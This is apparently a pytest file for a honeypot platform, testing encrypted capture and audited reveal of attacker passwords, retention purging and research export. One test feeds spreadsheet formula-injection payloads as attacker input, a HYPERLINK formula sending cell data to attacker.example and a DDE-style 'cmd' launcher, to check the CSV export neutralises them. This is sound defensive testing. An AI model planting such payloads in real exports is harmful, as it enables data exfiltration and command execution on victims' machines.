"""Research capture on the manager: a sensor's capture level over the API, the audited reveal of a captured
password, retention, and the research export."""
import argparse
import csv
import io
import json
import uuid
from datetime import timedelta

import pytest
from django.db import transaction
from django.test import Client as HttpClient

from deceptionfield import capture, research, services
from deceptionfield.cli import run_research_export
from deceptionfield.contracts import Detail
from deceptionfield.models import AuditEvent, Finding, Observation, Revision, Sensor

from factories import BASE

pytestmark = pytest.mark.django_db
API = "/api/v1"
MANIFEST = {"listeners": [{"id": "ftp", "protocol": "ftp", "port": 2121}], "placements": []}


def call(user, method, path, body=None):
    http = HttpClient()
    http.force_login(user)
    return getattr(http, method)(path, data=json.dumps(body) if body is not None else None,
                                 content_type="application/json")


def sign_in(site="a1", name="sftp", password="Hunter2!", observed=BASE, level="research", username="root",
            commands=("LIST", "RETR backup.tar")):
    """A research FTP sign-in on `site`, stored as ingest stores it, and the finding it raised."""
    sensor = Sensor.objects.filter(pk=name).first() or Sensor.objects.create(
        site_id=site, name=name, credential=name.ljust(64, "x"), capture=level)
    revision = Revision.objects.create(sensor=sensor, digest=uuid.uuid4().hex * 2, manifest=MANIFEST, actor="t")
    detail = Detail.model_validate({**capture.stream(b"", 10, 0.5), "credential": capture.credential(
        "ftp", username, password, research=True), "session": capture.session(list(commands))})
    obs = Observation.objects.create(event_id=uuid.uuid4(), sensor=sensor, revision=revision, observed=observed,
                                     audience="restricted", listener="ftp", peer="203.0.113.7",
                                     detail=services.stored_detail(sensor, detail))
    finding = Finding(evidence=obs, title="t", reason="r", rule="decoy-credential-tried", severity="high")
    with transaction.atomic():
        return services.record_findings(sensor.site, [finding])[0]


def test_the_csv_export_never_holds_a_formula(tenants, tmp_path):
    """OPS-149: a name or command an attacker typed at a decoy opens in a spreadsheet as text, not as a formula."""
    formula = '=HYPERLINK("http://attacker.example/?"&A2,"open")'
    sign_in(username=formula, password="+cmd|' /C calc'!A0", commands=("@SUM(1)", "LIST"))
    out = tmp_path / "research.csv"
    run_research_export(argparse.Namespace(client=None, since=None, format="csv", passwords=True, out=out))
    row = next(csv.DictReader(io.StringIO(out.read_text())))
    assert row["username"] == "'" + formula and row["password"] == "'+cmd|' /C calc'!A0"
    assert row["commands"] == "'@SUM(1)\nLIST"
    assert not any(value.startswith(("=", "+", "-", "@")) for value in row.values())


def test_the_password_is_stored_encrypted_and_revealed_only_to_an_mssp_admin(tenants):
    finding = sign_in()
    stored = json.dumps(Observation.objects.get(pk=finding.evidence_id).detail)
    assert "Hunter2!" not in stored and "secret_enc" in stored
    for name in ("viewer_a", "admin_a", "analyst"):
        assert call(tenants.users[name], "post", f"{API}/findings/{finding.pk}/reveal-password").status_code in (403, 404)
    assert not AuditEvent.objects.filter(action="finding.reveal-password").exists()
    response = call(tenants.users["boss"], "post", f"{API}/findings/{finding.pk}/reveal-password")
    assert response.status_code == 200 and response.json() == {"password": "Hunter2!"}
    audit = AuditEvent.objects.get(action="finding.reveal-password")
    assert audit.actor == "boss" and audit.target_id == str(finding.pk) and "Hunter2!" not in json.dumps(audit.detail)


def test_nothing_to_reveal_is_not_found(tenants):
    finding = sign_in(level="standard")
    assert "secret_enc" not in json.dumps(Observation.objects.get(pk=finding.evidence_id).detail)
    assert call(tenants.users["boss"], "post", f"{API}/findings/{finding.pk}/reveal-password").status_code == 404
    assert call(tenants.users["boss"], "post", f"{API}/findings/{tenants.findings['a1'].pk}/reveal-password").status_code == 404


def test_purge_drops_the_cleartext_and_session_past_retention_and_keeps_the_rest(tenants, settings):
    settings.RESEARCH_RETENTION_DAYS = 30
    old, fresh = sign_in(observed=BASE - timedelta(days=31)), sign_in(observed=BASE)
    assert research.purge(BASE) == 1
    kept = Observation.objects.get(pk=old.evidence_id).detail
    assert "session" not in kept and "secret_enc" not in kept["credential"]
    assert kept["credential"]["username"] == "root" and kept["credential"]["password_length"] == 8
    assert "secret_enc" in Observation.objects.get(pk=fresh.evidence_id).detail["credential"]
    assert research.purge(BASE) == 0


def test_an_mssp_admin_sets_a_sensors_capture_level(tenants):
    path = f"{API}/sensors/sa1/capture"
    assert call(tenants.users["admin_a"], "put", path, {"capture": "standard"}).status_code == 403
    assert call(tenants.users["member_b"], "put", path, {"capture": "standard"}).status_code == 404
    assert call(tenants.users["boss"], "put", path, {"capture": "verbose"}).status_code == 422
    body = call(tenants.users["boss"], "put", path, {"capture": "standard"}).json()
    assert (body["capture"], body["capture_own"]) == ("standard", "standard")
    assert Sensor.objects.get(pk="sa1").capture_level == "standard"
    body = call(tenants.users["boss"], "put", path, {"capture": None}).json()
    assert (body["capture"], body["capture_own"]) == ("research", None)
    assert list(AuditEvent.objects.filter(action="sensor.capture").values_list("detail", flat=True)) == [
        {"capture": "standard"}, {"capture": "default"}]
    assert call(tenants.users["viewer_a"], "get", path.rsplit("/", 1)[0]).json()["capture"] == "research"


def test_the_export_holds_what_decoys_learned_and_the_password_only_when_asked(tenants, tmp_path, capsys):
    sign_in()
    sign_in(site="b1", name="sftpb", password="Spring2025")
    rows = [json.loads(line) for line in research.export(["a"]).splitlines()]
    assert len(rows) == 1 and rows[0]["client"] == "a" and rows[0]["username"] == "root"
    assert rows[0]["commands"] == ["LIST", "RETR backup.tar"] and rows[0]["rule"] == "decoy-credential-tried"
    assert rows[0]["password_mask"] == "Ulllllds" and rows[0]["password_length"] == 8
    assert "password" not in rows[0]
    out = tmp_path / "research.csv"
    run_research_export(argparse.Namespace(client=None, since=None, format="csv", passwords=True, out=out))
    table = list(csv.DictReader(io.StringIO(out.read_text())))
    assert {row["client"]: row["password"] for row in table} == {"a": "Hunter2!", "b": "Spring2025"}
    assert table[0]["commands"] == "LIST\nRETR backup.tar"
    assert out.stat().st_mode & 0o777 == 0o600
    run_research_export(argparse.Namespace(client="b", since="2000-01-01", format="jsonl", passwords=False, out=None))
    assert [json.loads(line)["client"] for line in capsys.readouterr().out.splitlines()] == ["b"]
